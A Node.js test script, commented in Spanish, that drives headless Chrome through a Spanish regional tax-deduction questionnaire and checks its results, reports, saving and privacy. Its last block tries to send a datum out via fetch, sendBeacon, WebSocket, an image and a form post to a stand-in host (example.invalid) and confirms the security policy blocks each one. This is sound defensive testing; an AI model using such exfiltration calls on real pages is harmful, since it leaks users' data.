// Recorre la web compilada en un Chrome sin ventana, a 360 px, comunidad por comunidad. Sin dependencias.
//   npm run build && npm run recorrido            → todas
//   npm run recorrido -- madrid galicia           → solo esas
// Marca todas las situaciones, rellena todos los campos, limita la cuota, guarda, recarga y recupera. También prueba el buscador.
// Privacidad: ninguna respuesta sale del navegador, ni a otra web ni a la nuestra, y nada se guarda sin pedirlo.
import { spawn } from 'node:child_process';
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const PUERTO = 20000 + (process.pid % 20000); // distinto en cada proceso: se pueden lanzar varios a la vez
const WEB = `http://127.0.0.1:${PUERTO}/`;
const TODAS = ['madrid', ...readdirSync(new URL('../src/data/comunidades/', import.meta.url)).map((f) => f.replace('.json', ''))];
const pedidas = process.argv.slice(2);
const malas = pedidas.filter((c) => !TODAS.includes(c));
if (malas.length) { console.error(`No existe: ${malas.join(', ')}`); process.exit(1); }
const CHROME = [process.env.CHROME, '/usr/bin/google-chrome', 'C:/Program Files/Google/Chrome/Application/chrome.exe', '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome'].find((x) => x && existsSync(x));
if (!CHROME) { console.error('No encuentro Chrome: indica su ruta en la variable CHROME.'); process.exit(1); }

const espera = (ms) => new Promise((r) => setTimeout(r, ms));
async function hasta(que, f) {
  for (let i = 0; i < 150; i++) { try { const x = await f(); if (x) return x; } catch { /* aún no */ } await espera(100); }
  throw new Error(`Se agotó la espera: ${que}`);
}

const perfil = mkdtempSync(join(tmpdir(), 'recorrido-'));
const web = spawn(process.execPath, ['scripts/servir.mjs'], { cwd: new URL('..', import.meta.url), env: { ...process.env, PUERTO }, stdio: ['ignore', 'ignore', 'inherit'] });
const chrome = spawn(CHROME, ['--headless=new', '--remote-debugging-port=0', `--user-data-dir=${perfil}`, '--no-first-run', 'about:blank'], { stdio: 'ignore' });
const fallos = [];
try {
  await hasta('la web', async () => web.exitCode === null && (await fetch(WEB)).ok);
  const puerto = await hasta('Chrome', () => readFileSync(join(perfil, 'DevToolsActivePort'), 'utf8').split('\n')[0]);
  const pagina = await hasta('una pestaña', async () => (await (await fetch(`http://127.0.0.1:${puerto}/json`)).json()).find((x) => x.type === 'page'));
  const ws = new WebSocket(pagina.webSocketDebuggerUrl);
  await new Promise((r, no) => { ws.onopen = r; ws.onerror = no; });

  let n = 0, comunidad = '', atacando = false, pedidos = [];
  const pendientes = new Map();
  const mal = (texto) => { fallos.push(`${comunidad}: ${texto}`); };
  ws.onmessage = ({ data }) => {
    const m = JSON.parse(data);
    if (m.id) { pendientes.get(m.id)?.(m); pendientes.delete(m.id); return; }
    if (m.method === 'Runtime.exceptionThrown') mal(`excepción: ${m.params.exceptionDetails.exception?.description ?? m.params.exceptionDetails.text}`);
    if (atacando) return; // los bloqueos de la última prueba son lo que se busca
    // Aquí salen también los bloqueos de la política de seguridad.
    if (m.method === 'Log.entryAdded' && m.params.entry.level === 'error') mal(`consola: ${m.params.entry.text}`);
    if (m.method === 'Network.requestWillBeSent' && !m.params.request.url.startsWith(WEB) && !m.params.request.url.startsWith('data:')) mal(`petición fuera de la web: ${m.params.request.url}`);
    if (m.method === 'Network.requestWillBeSent' && m.params.request.url.startsWith(WEB)) {
      const { url, method, hasPostData } = m.params.request, { pathname, search } = new URL(url);
      pedidos.push(pathname);
      if (method !== 'GET' || hasPostData || search) mal(`petición con datos: ${method} ${url}`);
    }
    if (m.method === 'Network.webSocketCreated') mal(`conexión abierta: ${m.params.url}`);
  };
  const cdp = (method, params = {}) => new Promise((r) => { pendientes.set(++n, r); ws.send(JSON.stringify({ id: n, method, params })); });
  const js = async (codigo) => {
    const { result, error } = await cdp('Runtime.evaluate', { awaitPromise: true, returnByValue: true, expression: `(async () => {
      const $ = (s) => document.querySelector(s), todos = (s) => [...document.querySelectorAll(s)];
      const pon = (e, v, t) => { e.value = v; e.dispatchEvent(new Event(t, { bubbles: true })); };
      const hasta = async (que, f) => { for (let i = 0; i < 150; i++) { if (f()) return; await new Promise((r) => setTimeout(r, 50)); } throw new Error('Se agotó la espera: ' + que); };
      ${codigo} })()` });
    if (error || result.exceptionDetails) throw new Error(error?.message ?? result.exceptionDetails.exception?.description);
    return result.result.value;
  };
  const cargar = async (ruta = '') => {
    await js('window.vieja = true');
    await cdp('Page.navigate', { url: WEB + ruta });
    await hasta('la portada', () => js(`return !window.vieja && document.readyState === 'complete'`));
  };
  for (const d of ['Page', 'Runtime', 'Log', 'Network']) await cdp(`${d}.enable`);
  await cdp('Emulation.setDeviceMetricsOverride', { width: 360, height: 1500, deviceScaleFactor: 1, mobile: true });

  for (comunidad of pedidas.length ? pedidas : TODAS) {
    const antes = fallos.length;
    try {
      pedidos = [];
      await cargar();
      const r = await js(`
        pon($('#comunidad'), '${comunidad}', 'change'); $('#nacimiento').value = '1995';
        for (let i = 0; i < 40 && document.body.dataset.pantalla !== 'fin'; i++) {
          for (const e of todos('input[name=situacion], input[name^="anio-"], input[name=dependiente]')) if (e.offsetParent && !e.checked) e.click();
          for (const e of todos('[data-campo=nacido]')) if (e.offsetParent && !e.value) pon(e, '2022', 'input');
          $('#asistente').requestSubmit(); await new Promise((r) => setTimeout(r, 150));
        }
        await hasta('el resultado', () => document.body.dataset.pantalla === 'fin' && $('.revision > li'));
        if ($('input[type=file]')) throw new Error('El cuestionario no debe admitir archivos');
        if (!$('#aviso-fiscal')?.getClientRects().length) throw new Error('Falta el aviso fiscal en el resultado');
        const filas = todos('.revision > li');
        for (const l of filas) {
          pon(l.querySelector('select'), 'no', 'change');
          for (let v = 0; v < 4; v++) for (const e of l.querySelectorAll('.datos select, .datos input')) {
            if (e.closest('[hidden]') || e.value) continue;
            if (e.tagName === 'SELECT') pon(e, e.options[1].value, 'change'); else pon(e, '1.000', 'input');
          }
        }
        $('#limites').open = true;
        for (const a of [2022, 2023, 2024, 2025]) for (const [c, v] of [['0500', '20.000'], ['0546', '3.000'], ['0570', '100'], ['0571', '750']]) pon($('#c' + c + '-' + a), v, 'input');
        const nombre = (l) => l.closest('.deduccion').querySelector('h2').textContent + ' ' + l.querySelector('.anio').textContent;
        const con = filas.filter((l) => !l.querySelector('.cuenta').classList.contains('sin'));
        const falta = filas.filter((l) => !con.includes(l) && /Para calcularla/.test(l.innerText)).map(nombre);
        const raras = filas.filter((l) => /NaN|undefined|Infinity|null/.test(l.innerText)).map(nombre);
        const req = todos('.requisitos')[0], ver = () => req.querySelector('summary').textContent;
        const antes = ver(); req.open = true; req.querySelector('input').click();
        const marcado = ver();
        let hoja; const crear = URL.createObjectURL, pulsar = HTMLAnchorElement.prototype.click;
        URL.createObjectURL = (b) => { hoja = b; return crear(b); }; HTMLAnchorElement.prototype.click = () => {};
        $('#para-asesor').click(); await hasta('el informe', () => hoja);
        URL.createObjectURL = crear; HTMLAnchorElement.prototype.click = pulsar;
        const informe = await hoja.text();
        const rastro = [document.cookie, location.search, location.hash, ...Object.keys(localStorage), ...Object.keys(sessionStorage)].filter(Boolean);
        $('#guardar').click();
        return { rastro, marca: antes !== marcado && marcado, informe: { secciones: informe.split('<section').length - 1, sin: informe.split('De dónde sale:</b> <a').length - 1, raro: /undefined|NaN|[[]object/.test(informe), hecho: informe.includes('☑') }, barras: todos('.barra-anio').length, papeles: todos('#lista-papeles li').length, filas: filas.length, con: con.length, falta, raras, ancho: document.documentElement.scrollWidth, tabla: $('#ahorro-anios').innerText, avisos: $('#ahorro-avisos').innerText };`);
      if (r.rastro.length) mal(`queda rastro sin haber pedido guardar: ${r.rastro.join(', ')}`);
      const sinPedir = TODAS.filter((c) => c !== 'madrid' && !pedidos.some((p) => p.startsWith(`/_astro/${c}.`)));
      if (sinPedir.length) mal(`lo que se descarga delata la comunidad elegida: no se pide ${sinPedir.join(', ')}`);
      if (!r.con) mal('no se calcula ninguna deducción');
      if (r.falta.length) mal(`rellenadas y aún piden datos: ${r.falta.join(', ')}`);
      if (r.raras.length) mal(`texto raro en: ${r.raras.join(', ')}`);
      if (!r.marca) mal('al marcar un requisito no cambia lo que queda');
      if (r.informe.secciones !== r.filas || r.informe.sin || r.informe.raro || !r.informe.hecho) mal(`el informe para el asesor no está completo: ${JSON.stringify(r.informe)}`);
      if (!r.barras || !r.papeles) mal('faltan las barras o los papeles');
      if (r.ancho > 360) mal(`se sale de la pantalla: ${r.ancho} px`);
      if (!r.avisos.includes('lo que queda de tu cuota')) mal('no avisa de lo que no cabe en la cuota');
      await cargar();
      const otra = await js(`$('#recuperar').click(); await hasta('lo guardado', () => document.body.dataset.pantalla === 'fin' && $('#ahorro-anios').innerText.includes('Total')); return [$('#ahorro-anios').innerText, todos('.requisitos')[0].querySelector('summary').textContent];`);
      if (otra[1] !== r.marca) mal('no recupera los requisitos marcados');
      if (otra[0] !== r.tabla) mal(`al recuperar lo guardado cambia la tabla:\n${r.tabla}\n---\n${otra[0]}`);
      for (const ruta of [`comunidades/${comunidad}/`, ...(comunidad === 'madrid' ? ['reglas/'] : [])]) {
        await cargar(ruta);
        const b = await js(`
          const fichas = todos('.fichas > details'), nombre = (d) => d.querySelector('summary').firstChild.textContent;
          const vistas = (q) => { pon($('#buscar'), q, 'input'); return todos('.fichas > details').filter((d) => d.offsetParent).map(nombre); };
          const ultima = nombre(fichas.at(-1));
          return { caja: !!$('#buscar').offsetParent, ultima, halla: vistas(ultima), nada: vistas('zzzz').length, todas: vistas('').length, total: fichas.length, ancho: document.documentElement.scrollWidth };`);
        if (!b.caja || !b.halla.includes(b.ultima) || b.halla.length === b.total || b.nada || b.todas !== b.total || b.ancho > 360) mal(`falla el buscador de ${ruta}: ${JSON.stringify(b)}`);
      }
      console.log(`${fallos.length === antes ? 'bien' : 'MAL '} ${comunidad}: ${r.con} de ${r.filas} con cuenta`);
    } catch (e) { mal(e.message); console.log(`MAL  ${comunidad}`); }
    await js('localStorage.clear()');
  }
  // Se intenta sacar un dato por todas las vías: la política de seguridad tiene que pararlas.
  comunidad = 'privacidad';
  await cargar();
  atacando = true;
  const paradas = await js(`
    const vistas = new Set(); addEventListener('securitypolicyviolation', (e) => vistas.add(e.effectiveDirective + ' ' + e.blockedURI));
    const fuera = 'https://example.invalid/?dato=1', dentro = location.origin + '/robo?dato=1';
    let respondidas = 0;
    for (const u of [fuera, dentro]) { await fetch(u, { mode: 'no-cors' }).then(() => respondidas++, () => {}); navigator.sendBeacon(u, 'dato'); }
    try { new WebSocket('wss://example.invalid/'); } catch { /* también vale */ }
    new Image().src = fuera;
    const f = document.createElement('form'); f.action = fuera; f.method = 'post'; document.body.append(f); HTMLFormElement.prototype.submit.call(f);
    await new Promise((r) => setTimeout(r, 500));
    const directivas = [...vistas].map((v) => v.split(' ')[0]);
    return { respondidas, conexiones: directivas.filter((d) => d === 'connect-src').length, faltan: ['connect-src', 'img-src', 'form-action'].filter((d) => !directivas.includes(d)) };`);
  if (paradas.respondidas || paradas.faltan.length || paradas.conexiones < 3) mal(`la política de seguridad deja pasar algo: ${JSON.stringify(paradas)}`);
  else console.log('bien privacidad: no sale nada');
  await Promise.race([cdp('Browser.close'), espera(2000)]);
} catch (e) { fallos.push(e.message); } finally {
  web.kill(); chrome.kill();
  await espera(500);
  try { rmSync(perfil, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 }); } catch { /* Chrome aún lo tiene abierto: es temporal */ }
}
if (fallos.length) { console.error(`\n${fallos.join('\n')}`); process.exit(1); }
